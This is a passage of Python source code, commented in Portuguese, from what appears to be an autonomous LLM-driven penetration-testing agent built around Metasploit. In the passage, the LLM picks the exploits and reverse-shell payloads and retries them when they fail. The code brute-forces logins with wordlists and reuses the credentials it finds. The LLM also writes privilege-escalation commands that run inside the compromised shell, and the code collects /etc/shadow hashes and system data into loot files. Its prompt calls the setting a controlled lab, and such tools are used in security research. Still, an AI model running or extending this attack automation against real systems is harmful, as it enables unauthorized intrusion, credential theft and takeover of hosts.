                print(f"{C_RED}[LLM] Sem decisao JSON valida para a porta {port}. Pulando.{C_RESET}")
                self.state.set_port(port, "skipped", tried=tried, note="sem JSON do LLM")
                self.state.save()
                continue
            if derrs:
                print(f"{C_YELLOW}[SCHEMA] {'; '.join(derrs)}{C_RESET}")

            strategy = decision["strategy"]              # ja coagido ao enum fechado
            if not self.allow_brute and strategy == llm_schema.Strategy.BRUTE_FORCE:
                print(f"{C_YELLOW}[POLICY] Brute force desativado: ignorando 'brute_force' na porta {port}.{C_RESET}")
                strategy = llm_schema.Strategy.SKIP
            module = decision["module_name"]
            llm_options = dict(decision["options"])
            confidence = decision["confidence"]
            reason = decision["reason"]

            _msf_strats = (llm_schema.Strategy.EXPLOIT_CVE,
                           llm_schema.Strategy.BRUTE_FORCE,
                           llm_schema.Strategy.ENUMERATION)
            if strategy in _msf_strats:
                _eng = "METASPLOIT (TIER A/B)"
                _why = "modulo: %s" % (module or "(a definir via msfconsole)")
            elif strategy == llm_schema.Strategy.MANUAL:
                _eng = "MANUAL (TIER C / RAG-guided)"
                _why = ("LLM decidiu exploracao manual guiada por RAG: Metasploit "
                        "NAO cobre esta classe (ex.: logica/injecao de app web SPA)")
            else:
                _eng = "NENHUM"; _why = "LLM decidiu nao atacar (skip)"
            self.record_engine(port, _eng, strategy=strategy, detail=_why)
            # item 7: captura a etapa para a narrativa didatica
            self.add_explain_step(port, banner, strategy, _eng, confidence, reason, rag_context)
            print(f"{C_BLUE}[AI] Decisao: {strategy.upper()} | Modulo: '{module}' | "
                  f"Confianca: {confidence} | MOTOR: {_eng}{C_RESET}")
            if strategy == llm_schema.Strategy.MANUAL:
                print(f"{C_MAGENTA}[MOTOR] Porta {port}: EXPLORACAO MANUAL (TIER C) guiada por RAG "
                      f"- Metasploit NAO cobre esta classe (sem modulo).{C_RESET}")
            elif strategy in _msf_strats:
                print(f"{C_MAGENTA}[MOTOR] Porta {port}: via METASPLOIT ({strategy}) - {_why}.{C_RESET}")

            if strategy == llm_schema.Strategy.MANUAL:
                self.run_manual_exploit(port, banner, web_context, rag_context)
                _ok = bool(self.manual_access and str(self.manual_access.get("port")) == str(port))
                if _ok:
                    self.record_engine(port, "MANUAL (TIER C / RAG-guided)",
                                       outcome="PWNED (foothold manual via TIER C, sem sessao MSF)")
                    self.update_explain_outcome(port, "PWNED via TIER C (foothold manual)",
                                                proof=(self.manual_access or {}).get("proof", ""))
                    self.state.set_port(port, "success", tried=tried + ["manual"])
                else:
                    self.record_engine(port, "MANUAL (TIER C / RAG-guided)", outcome="falhou")
                    self.update_explain_outcome(port, "falhou (TIER C sem prova de execucao)")
                    self.state.set_port(port, "failed", tried=tried + ["manual"], exhausted=True)
                self._checkpoint()
                # so PARA no 1o acesso no modo foothold; em cobertura, segue.
                if (self.session_id or self.manual_access) and self.objective == "foothold":
                    break
                continue
            if strategy == llm_schema.Strategy.SKIP or not module:
                print(f"{C_YELLOW}[AI] O modelo decidiu nao atacar a porta {port}.{C_RESET}")
                self.update_explain_outcome(port, "sem ataque (skip)")
                self.state.set_port(port, "skipped", tried=tried)
                self._checkpoint()
                continue

            if self.allow_brute and ("login" in module or "credential" in module): strategy = "brute_force"

            if not module.startswith("auxiliary") and not module.startswith("exploit"):
                if module.startswith("scanner") or module.startswith("admin"):
                    module = "auxiliary/" + module

            # --- BLINDAGEM DEFINITIVA DO PARSER ---
            # 1. Limpa o nome removendo qualquer prefixo indesejado
            clean_name = module.replace("exploit/", "").replace("auxiliary/", "").strip("/")

            # 2. Verifica se o modulo existe
            if not self.msf.verify_module_exists("auxiliary", clean_name) and \
               not self.msf.verify_module_exists("exploit", clean_name):
                METRICS.record_hallucination("modulo_inexistente", module)
                # Autocorrecao AUTONOMA: o erro volta ao LLM para ele re-decidir
                # (sem heuristica hardcoded de substituicao de modulo).
                # TIER A: pergunta ao msfconsole os modulos REAIS desta instalacao
                # e entrega os nomes exatos ao LLM (nomes mudam entre versoes).
                search_out = ""
                try:
                    search_out = self.msf.search_modules(banner.strip())
                    if not search_out.strip():
                        search_out = self.msf.search_modules(module.split("/")[-1])
                except Exception:
                    pass
                if search_out.strip():
                    print(f"{C_MAGENTA}=== [SEARCH] modulos reais encontrados ==={C_RESET}")
                    print(f"{C_MAGENTA}{search_out}{C_RESET}")
                fix_prompt = (f"O modulo Metasploit '{module}' nao existe nesta instalacao.\n"
                              f"Servico/banner: {banner}\n"
                              f"RESULTADOS REAIS do comando search nesta instalacao "
                              f"(escolha UM destes nomes EXATOS, se algum servir):\n"
                              f"{search_out or '(search sem resultados)'}\n"
                              f"Contexto (RAG):\n{rag_context}\n"
                              f"Responda SOMENTE JSON com um modulo Metasploit REAL e valido: "
                              f'{{"module_type":"auxiliary|exploit","module_name":"cat/serv/mod","strategy":"enumeration|brute_force|exploit_cve"}}')
                fresp = self.ask_llm_robust(fix_prompt, expect_json=True)
                fdec, _ferrs = llm_schema.validate_decision(fresp)
                fixed = ""
                if fdec:
                    fixed = fdec["module_name"]
                    if fdec["strategy"] != llm_schema.Strategy.SKIP:
                        strategy = fdec["strategy"]
                if fixed:
                    module = fixed
                    clean_name = fixed.replace("exploit/", "").replace("auxiliary/", "").strip("/")
                if not (self.msf.verify_module_exists("auxiliary", clean_name) or
                        self.msf.verify_module_exists("exploit", clean_name)):
                    print(f"{C_RED}[ERRO] Modulo invalido e o LLM nao forneceu alternativa valida. Pulando.{C_RESET}")
                    continue

            # 3. Define o tipo cravado baseado na estrategia da IA
            if strategy == "exploit_cve":
                m_type = "exploit"
            else:
                m_type = "auxiliary"
                
            m_name = clean_name

            opts = {"RHOSTS": self.target_ip, "RPORT": int(port)}
            opts.update(llm_options)

            # LHOST/LPORT DETERMINISTICOS p/ exploit: payloads reverse (default de
            # muitos modulos, incl. php/meterpreter_reverse_tcp) EXIGEM LHOST, e
            # varios exploits que servem um stager por HTTP montam a URL com LHOST
            # (ex.: http://<LHOST>:<SRVPORT>/payload.php). O LLM nem sempre injeta
            # esse IP de infra e o card pode nao traze-lo -> sem LHOST o alvo nao
            # busca o payload e NENHUMA sessao e criada (o modulo "falha" sem erro
            # obvio). Fixamos o IP do atacante, que o pipeline conhece. SRVHOST, se
            # ausente, tambem aponta p/ o atacante (senao faz bind em 0.0.0.0, ok).
            if strategy == "exploit_cve":
                opts.setdefault("LHOST", self.attacker_ip)
                opts.setdefault("LPORT", 4444)

            if strategy in ("exploit_cve", "enumeration"):
                self._inject_creds(m_type, m_name, opts, port)
            if strategy != "skip":
                print(f"\n{C_MAGENTA}>>> [FASE 3] EXPLORACAO ({strategy.upper()}){C_RESET}")
            
            if strategy == "brute_force":
                wl = wordlists.resolve()
                if not (wl["userpass_file"] or wl["pass_file"]):
                    print(f"{C_YELLOW}[SKIP] Sem wordlist disponivel.{C_RESET}")
                    continue
                print(f"{C_YELLOW}[*] Brute force (arquivo) em {m_name} | {wl['stats']}{C_RESET}")
                before_sid = self._max_sid()
                out = self.msf.run_login_scanner(m_name, opts,
                                                 userpass_file=wl["userpass_file"],
                                                 user_file=wl["user_file"],
                                                 pass_file=wl["pass_file"],
                                                 timeout=self._t("brute")) or ""
                if "is blocked" in out.lower() or "many connection errors" in out.lower():
                    self._blocked_ports.add(port)
                    print(f"{C_RED}[CONNECTION WALL] {m_name}: host bloqueou conexoes (max_connect_errors); nao insistir nesta porta.{C_RESET}")
                creds = re.findall(r"(?:Success|Login Successful|succeeded)[^\n]*", out)
                for _cl in creds:
                    _m = re.search(r"'([^':]+):([^']*)'", _cl)
                    if _m: self._add_cred(port, banner, _m.group(1), _m.group(2))
                sid = self._max_sid()
                if sid and sid != before_sid:
                    self.session_id = sid
                    self.history.append(f"[SUCESSO] Porta {port} via {m_name} (sessao {sid})")
                    self.record_engine(port, "METASPLOIT (TIER A/B)",
                                       outcome=f"PWNED (sessao {sid} via MSF {m_name})")
                    print(f"\n{C_GREEN}[***] PWNED! Sessao {sid} via {m_name}.{C_RESET}")
                elif creds:
                    self.history.append(f"[CRED] Porta {port} via {m_name}: {creds[:3]}")
                    print(f"\n{C_GREEN}[+] Credenciais validas: {creds[:3]}{C_RESET}")
                else:
                    print(f"\n{C_RED}[FALHA] Nenhuma credencial valida na wordlist.{C_RESET}")

            elif strategy == "enumeration":
                print(f"{C_YELLOW}[*] Executando Scanner (Run Once)...{C_RESET}")
                try:
                    self.msf.run_module(m_type, m_name, opts, timeout=self._t("enumeration"))
                    time.sleep(4)
                    print(f"{C_GREEN}[INFO] Scanner finalizado.{C_RESET}")
                except Exception as e: print(f"{C_RED}[ERRO] {e}{C_RESET}")

            # --- DEBUG DETALHADO DO EXPLOIT COM AUTO-RETRY ---
            elif strategy == "exploit_cve":
                print(f"{C_YELLOW}[*] Iniciando cadeia de Exploit (com Auto-Retry AI)...{C_RESET}")
                
                max_attempts = 3
                tried_payloads = set()
                compat_wall = False
                for attempt in range(1, max_attempts + 1):
                    opts["DisablePayloadHandler"] = opts.get("DisablePayloadHandler", "false")
                    if opts.get("PAYLOAD"):
                        tried_payloads.add(opts["PAYLOAD"])
                    
                    print(f"\n{C_YELLOW}[DEBUG] Tentativa {attempt}/{max_attempts} - Executando {m_type}/{m_name}{C_RESET}")
                    print(f"{C_YELLOW}[DEBUG] Opcoes injetadas pela IA: {opts}{C_RESET}")
                    
                    mod_output = self.msf.run_module(m_type, m_name, opts,
                                                     timeout=self._t("exploit")) or ""
                    if mod_output and "unknown datastore option" in mod_output.lower():
                        for _opt in re.findall(r"(?i)Unknown datastore option:?\s*([A-Za-z0-9_]+)", mod_output):
                            METRICS.record_hallucination("opcao_inexistente", f"{m_name}: {_opt}")
                    if mod_output.strip():
                        print(f"{C_YELLOW}[MSF OUTPUT]\n{mod_output}{C_RESET}")
                    _wait = self._t("exploit_wait")
                    print(f"{C_YELLOW}[DEBUG] Exploit enviado. Aguardando {_wait}s...{C_RESET}")
                    time.sleep(_wait)
                    
                    sessions = self.msf.client.call('session.list') or {}
                    if sessions:
                        sid = str(max([int(k) for k in sessions.keys()]))
                        if sid != self.session_id:
                            print(f"{C_GREEN}[***] SUCESSO ABSOLUTO! Exploit funcionou (Sessao {sid}){C_RESET}")
                            self.session_id = sid
                            self.history.append(f"[SUCESSO] Porta {port} via {m_type}/{m_name} (sessao {sid})")
                            self.record_engine(port, "METASPLOIT (TIER A/B)",
                                               outcome=f"PWNED (sessao {sid} via MSF {m_type}/{m_name})")
                            break # SESSAO OBTIDA
                    
                    print(f"{C_RED}[FALHA] Nenhuma sessao obtida na tentativa {attempt}.{C_RESET}")
                    _low = (mod_output or "").lower()
                    if ("is blocked" in _low or "many connection errors" in _low
                            or "max_connect_errors" in _low):
                        print(f"{C_RED}[CONNECTION WALL] Alvo recusando/limitando conexoes "
                              f"(host bloqueado por excesso de erros ou timeout de conexao). "
                              f"Nao e problema de payload/opcoes e retentar PIORA o bloqueio. "
                              f"Abortando este modulo e seguindo.{C_RESET}")
                        self._blocked_ports.add(port)
                        break
                    
                    # SE FALHOU, PEDE CORREÇÃO DO ERRO
                    if ("scramble" in _low or "invalid packet" in _low or "connection timed" in _low
                            or "wrong version number" in _low or "handshake failure" in _low
                            or "unsupported protocol" in _low or "sslv" in _low
                            or "no cipher" in _low or "not a compatible payload" in _low):
                        print(f"{C_RED}[COMPAT WALL] Cliente do Metasploit nao fala o protocolo "
                              f"deste servico antigo (auth/SSL/payload incompativel). Ajustar payload "
                              f"NAO resolve. Abortando o MSF e escalando para TIER C (cliente nativo).{C_RESET}")
                        compat_wall = True
                        break
                    if attempt < max_attempts:
                        print(f"{C_YELLOW}[*] Consultando a IA Estrategista para recalcular os parametros...{C_RESET}")
                        _enc_wall = "encoders failed to encode" in (mod_output or "").lower()
                        _tried_txt = ", ".join(sorted(tried_payloads)) or "(none)"
                        _wall_note = ""
                        if _enc_wall:
                            _wall_note = (
                                "ENCODER WALL: 'All encoders failed to encode' is a BadChars "
                                "incompatibility, NOT a transient error. ANOTHER php/* payload "
                                "will FAIL IDENTICALLY. You MUST do ONE of: (a) use a cmd/unix/* "
                                "or generic/* payload this module accepts; (b) switch module via "
                                "'module_name' to a DIFFERENT exploit for this app (e.g. an "
                                "upload-based one that writes a .php webshell). Do NOT pick "
                                "another php/* payload.\n")
                        retry_prompt = f"""
                        The exploit '{m_name}' failed to create a session on {self.target_ip}.
                        The options used were: {opts}
                        {_wall_note}
                        Payloads already tried (do NOT repeat any of these): {_tried_txt}
                        
                        REAL METASPLOIT OUTPUT (read it and fix the ACTUAL error):
                        ---
                        {mod_output[-1500:] if mod_output else "(no output captured)"}
                        ---
                        
                        Fix the problem shown above. Common fixes:
                        - "Unknown datastore option: X. Did you mean Y?" -> put X in
                          "remove_options" and set the correct option Y in "options".
                        - "All encoders failed to encode" / payload errors -> change PAYLOAD
                          (old PHP webapps: try "php/reverse_php" or "generic/shell_reverse_tcp";
                          cmd targets: "cmd/unix/reverse").
                        - "No target"/"Invalid target"/"Invalid payload for given target" ->
                          change TARGET index or align PAYLOAD with TARGET.
                        - "not vulnerable"/"does not appear" -> path/version wrong; fix
                          URI/TARGETURI/RPORT.
                        Use the EXACT option names this module accepts. Do NOT give up early.
                        If the SAME module cannot work (e.g. "All encoders failed to encode"
                        keeps happening because its BadChars are incompatible with every
                        payload, or it reports "not vulnerable"), you MAY switch to a
                        DIFFERENT real module for the same service/app via "module_name".
                        
                        OUTPUT FORMAT (JSON ONLY):
                        {{
                          "strategy": "exploit_cve",
                          "module_name": "optional/replacement/module (omit to keep current)",
                          "options": {{"OPT_NAME": "NEW_OPT_VALUE"}},
                          "remove_options": ["OPT_TO_REMOVE"],
                          "reason": "Explain exactly what you changed and why (cite the output)."
                        }}
                        """
                        resp = self.ask_llm_robust(retry_prompt, expect_json=True)
                        new_plan, _rerrs = llm_schema.validate_retry(resp)
                        if new_plan:
                            if _rerrs:
                                print(f"{C_YELLOW}[SCHEMA] retry: {'; '.join(_rerrs)}{C_RESET}")
                            # ATUALIZA COM NOVA SUGESTÃO (nome ja validado no schema)
                            nm = new_plan["module_name"]
                            if nm:
                                if self.msf.verify_module_exists("exploit", nm):
                                    m_type, m_name = "exploit", nm
                                    print(f"{C_BLUE}[AI] Trocando de modulo para: exploit/{m_name}{C_RESET}")
                                else:
                                    METRICS.record_hallucination("modulo_inexistente", nm)
                                    print(f"{C_RED}[AI] Modulo sugerido invalido: {nm} (mantendo o atual){C_RESET}")
                            for _rk in new_plan["remove_options"]:
                                opts.pop(_rk, None)
                            opts.update(new_plan["options"])
                            print(f"{C_BLUE}[AI AUTO-CORRECTION] {new_plan['reason'] or 'Parametros ajustados.'}{C_RESET}")
                        else:
                            print(f"{C_RED}[ERRO AI] Reajuste sem JSON valido; mantendo opcoes.{C_RESET}")
                
                if not self.session_id:
                    print(f"{C_RED}[FALHA GERAL] Todas as tentativas de exploit falharam.{C_RESET}")
                    # Escala p/ TIER C (manual) em servicos web: o LLM tenta via
                    # shell (webshell/PoC HTTP) o que o modulo MSF nao conseguiu.
                    if self._is_web(port, banner) or compat_wall:
                        print(f"{C_YELLOW}[*] Escalando para TIER C (exploracao manual)...{C_RESET}")
                        self.record_engine(port, "MANUAL (TIER C / RAG-guided)", strategy="manual",
                                           detail="escalou apos modulo Metasploit falhar (MSF nao resolveu)")
                        self.run_manual_exploit(port, banner, web_context, rag_context)
                        if self.manual_access and str(self.manual_access.get("port")) == str(port):
                            self.record_engine(port, "MANUAL (TIER C / RAG-guided)",
                                               outcome="PWNED (TIER C apos falha do MSF)")

            # --- desfecho da porta: estado (item 5) + narrativa (item 7) ---
            _access = bool(self.session_id or self.manual_access)
            if _access:
                _proof = (self.manual_access or {}).get("proof", "") if self.manual_access else ""
                self.update_explain_outcome(port, "PWNED (%s)" % ("sessao MSF" if self.session_id else "TIER C"), proof=_proof)
                self.state.set_port(port, "success", tried=tried + [strategy])
            elif port in self._blocked_ports:
                self.update_explain_outcome(port, "host bloqueou conexoes (connection wall)")
                self.state.set_port(port, "blocked", tried=tried + [strategy])
            else:
                _requeue = (strategy in (llm_schema.Strategy.BRUTE_FORCE,
                                         llm_schema.Strategy.ENUMERATION,
                                         llm_schema.Strategy.EXPLOIT_CVE)
                            and len(tried) + 1 < MAX_STRATS)
                if _requeue:
                    attack_queue.insert(0, (port, banner, f"'{strategy}' nao obteve shell", tried + [strategy]))
                    print(f"{C_YELLOW}[*] Estrategia '{strategy}' falhou na porta {port}; reconsultando o LLM por uma estrategia ALTERNATIVA...{C_RESET}")
                    self.state.set_port(port, "failed", tried=tried + [strategy], exhausted=False)
                else:
                    self.update_explain_outcome(port, "falhou (estrategias esgotadas)")
                    self.state.set_port(port, "failed", tried=tried + [strategy], exhausted=True)
            self._checkpoint()
            # MODO 1 (foothold): para no 1o acesso. MODO 2b (coverage_exploit):
            # NAO para — continua atacando os demais servicos.
            if _access and self.objective == "foothold":
                print(f"{C_GREEN}[!] Acesso obtido. Parando scan (objetivo: foothold).{C_RESET}")
                break
            if _access:
                print(f"{C_GREEN}[!] Acesso na porta {port}; cobertura continua nos demais servicos.{C_RESET}")

        if self.session_id:
            self.phase_4_post_exploitation()
            self.phase_5_privesc()
            self._checkpoint()
        self.store_attack_experience()
        self.generate_text_report()
        self.generate_explain_report()   # item 7: narrativa didatica

    def _add_cred(self, port, banner, user, pwd):
        """Guarda uma credencial valida obtida no brute para reuso/chaining."""
        svc = (self.services.get(port, {}).get("service", "") or banner or "")[:40]
        rec = {"port": port, "service": svc, "user": user, "pass": pwd}
        if rec not in self.found_creds:
            self.found_creds.append(rec)
            print(f"{C_GREEN}[CRED+] guardada {user}:{pwd} (porta {port}) para reuso/chaining{C_RESET}")

    def _inject_creds(self, m_type, m_name, opts, port):
        """Rede de seguranca: se ha credenciais obtidas e o modulo aceita nomes de
        opcao de credencial ainda nao preenchidos, injeta a melhor cred (prefere a
        do mesmo port). So age quando o modulo REALMENTE tem essas opcoes."""
        if not self.found_creds:
            return
        cred = next((c for c in reversed(self.found_creds) if str(c["port"]) == str(port)),
                    self.found_creds[-1])
        try:
            names = set(self.msf.module_option_names(m_type, m_name))
        except Exception:
            names = set()
        for u, p in (("USERNAME", "PASSWORD"), ("USER", "PASS"),
                     ("SMBUser", "SMBPass"), ("FTPUSER", "FTPPASS"),
                     ("DB_USERNAME", "DB_PASSWORD")):
            if u in names and p in names:
                if not opts.get(u):
                    opts[u] = cred["user"]
                if not opts.get(p):
                    opts[p] = cred["pass"]
                print(f"{C_BLUE}[CRED-INJECT] {u}/{p} = {cred['user']}:{cred['pass']} (cred obtida reutilizada){C_RESET}")
                break

    def phase_5_privesc(self, max_rounds=4):
        """FASE 5: se a sessao e de baixo privilegio (uid != 0), o LLM AUTORA
        comandos de escalonamento executados NA SHELL da sessao MSF ate uid=0."""
        if not self.session_id:
            return False
        info = self.evidence.get("shell_info", "") or ""
        if "uid=0(root)" in info:
            print(f"{C_GREEN}[PRIVESC] Ja e root (uid=0); escalonamento desnecessario.{C_RESET}")
            return True
        print(f"\n>>> [FASE 5] ESCALONAMENTO DE PRIVILEGIO (uid != 0)")

        def sh(cmd, wait=4):
            # timeout adaptativo (item 3): base de privesc escalada pelo RTT
            return self.session_exec(cmd, timeout=self._t("privesc"))

        enum = sh("id; uname -a; sudo -n -l 2>/dev/null; "
                  "find / -perm -4000 -type f 2>/dev/null | head -40; "
                  "ls -l /etc/passwd /etc/shadow 2>/dev/null; which gcc python perl", wait=6)
        print(f"{C_CYAN}{enum}{C_RESET}")

        rag_ctx = ""
        if self.use_rag and self.rag:
            try:
                docs = self.rag.query("linux privilege escalation SUID sudo kernel cron "
                                      "writable passwd root uid 0 gtfobins", k=5)
                rag_ctx = "\n\n".join(d.page_content for d in docs[:5])
            except Exception:
                pass

        history = [("initial enumeration", enum)]
        for rnd in range(1, max_rounds + 1):
            hist_txt = "\n".join(f"$ {c}\n{o[:600]}" for c, o in history[-4:])
            prompt = f"""
YOU ARE A PENTESTER escalating from a low-priv shell to ROOT on {self.target_ip}
(CONTROLLED LAB). You run commands INSIDE the compromised shell (uid != 0).

ENUMERATION AND HISTORY SO FAR:
{hist_txt}

KNOWLEDGE BASE (RAG):
{rag_ctx}

Author shell commands to escalate to uid=0(root). Prefer NON-INTERACTIVE one-liners
(no vim/less/--interactive in a non-tty shell). Consider: sudo NOPASSWD, SUID
GTFObins, world-writable /etc/passwd, cron, or a gcc kernel PoC (only if gcc exists).

Return JSON ONLY:
{{"commands": ["cmd1", "cmd2"], "success_check": "uid=0", "done": false, "reason": "what/why"}}
If the history already shows uid=0(root), set done=true.
"""
            resp = self.ask_llm_robust(prompt, expect_json=True)
            plan, errs = llm_schema.validate_action_plan(resp, default_check="uid=0")
            if plan is None:
                print(f"{C_RED}[PRIVESC] Sem JSON valido do LLM.{C_RESET}")
                break
            if errs:
                print(f"{C_YELLOW}[PRIVESC] schema: {'; '.join(errs)}{C_RESET}")
            print(f"{C_BLUE}[PRIVESC] {plan['reason'] or '(sem motivo)'}{C_RESET}")
            check = plan["success_check"]
            cmds = plan["commands"]
            if plan["done"] and not cmds:
                break
            for cmd in cmds:
                print(f"{C_YELLOW}[PRIVESC] $ {cmd}{C_RESET}")
                out = sh(cmd, wait=5)
                verify = sh("id", wait=2)
                combined = out + verify
                print(f"{C_CYAN}{out}{C_RESET}")
                history.append((cmd, combined))
                if "uid=0(root)" in combined:
                    print(f"{C_GREEN}[***] ROOT! Escalonamento bem-sucedido via: {cmd}{C_RESET}")
                    self.evidence["privesc"] = {"command": cmd, "output": combined[:1500]}
                    self.history.append(f"[PRIVESC ROOT] sessao {self.session_id}: {cmd}")
                    return True
        print(f"{C_RED}[PRIVESC] Nao escalou para root nesta execucao.{C_RESET}")
        return False

    def phase_4_post_exploitation(self):
        """FASE 4: LOOT automatico (item 6). Coleta DETERMINISTICA e read-only de
        contexto do alvo via a sessao MSF (sem LLM): identidade, OS, sudo, SUID,
        rede, cron e — se ja for root — hashes de /etc/shadow. Fica no evidence,
        no relatorio e num artefato loot_<ip>_<ts>.txt. Comandos sempre no ALVO."""
        print(f"\n>>> [FASE 4] POST-EXPLORACAO (LOOT automatico)")
        loot = {}
        # mapa rotulo -> comando (bounded, read-only; escopo = o host ja comprometido)
        probes = [
            ("id", "id; whoami 2>/dev/null; hostname"),
            ("os", "uname -a; cat /etc/os-release 2>/dev/null | head -5"),
            ("sudo", "sudo -n -l 2>/dev/null"),
            ("suid", "find / -perm -4000 -type f 2>/dev/null | head -40"),
            ("users", "cat /etc/passwd 2>/dev/null | head -40; ls -la /home 2>/dev/null"),
            ("network", "(ip -o a 2>/dev/null || ifconfig -a 2>/dev/null); "
                        "(ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null) | head -30"),
            ("cron", "ls -la /etc/cron* 2>/dev/null; crontab -l 2>/dev/null"),
        ]
        try:
            for key, cmd in probes:
                out = (self.session_exec(cmd) or "").strip()
                if out:
                    loot[key] = out[:2000]
                    print(f"{C_CYAN}--- {key} ---\n{out[:600]}{C_RESET}")
            id_out = loot.get("id", "")
            self.evidence["shell_info"] = id_out or self.evidence.get("shell_info", "")
            # Hashes so quando JA e root (nao escala aqui; privesc e a FASE 5).
            if "uid=0(root)" in id_out:
                sh = (self.session_exec("cat /etc/shadow 2>/dev/null | head -40") or "").strip()
                if sh and ":" in sh:
                    loot["hashes"] = sh[:2000]
                    print(f"{C_GREEN}[LOOT] /etc/shadow capturado (uid=0).{C_RESET}")
            self.evidence["loot"] = loot

            now = datetime.datetime.now()
            safe_ip = self.target_ip.replace(".", "_")
            fp = os.path.join(LOOT_DIR, f"loot_{safe_ip}_{now.strftime('%Y-%m-%d_%H-%M-%S')}.txt")
            with open(fp, "w", encoding="utf-8") as f:
                f.write("LOOT POS-EXPLORACAO\nALVO: %s\nSESSAO: %s\nDATA: %s\n%s\n"
                        % (self.target_ip, self.session_id, now, "=" * 50))
                for key, _cmd in probes + [("hashes", "")]:
                    if loot.get(key):
                        f.write("\n--- %s ---\n%s\n" % (key.upper(), loot[key]))
            print(f"{C_GREEN}[LOOT] artefato salvo: {fp}{C_RESET}")
            # mantem o pwned.txt legado p/ compatibilidade
            with open(f"{LOOT_DIR}/pwned.txt", "w", encoding="utf-8") as f:
                f.write(f"ALVO: {self.target_ip}\nSESSAO: {self.session_id}\nDADOS: {id_out}")
        except Exception as e:
            print(f"{C_RED}[LOOT] falha parcial na coleta: {e}{C_RESET}")

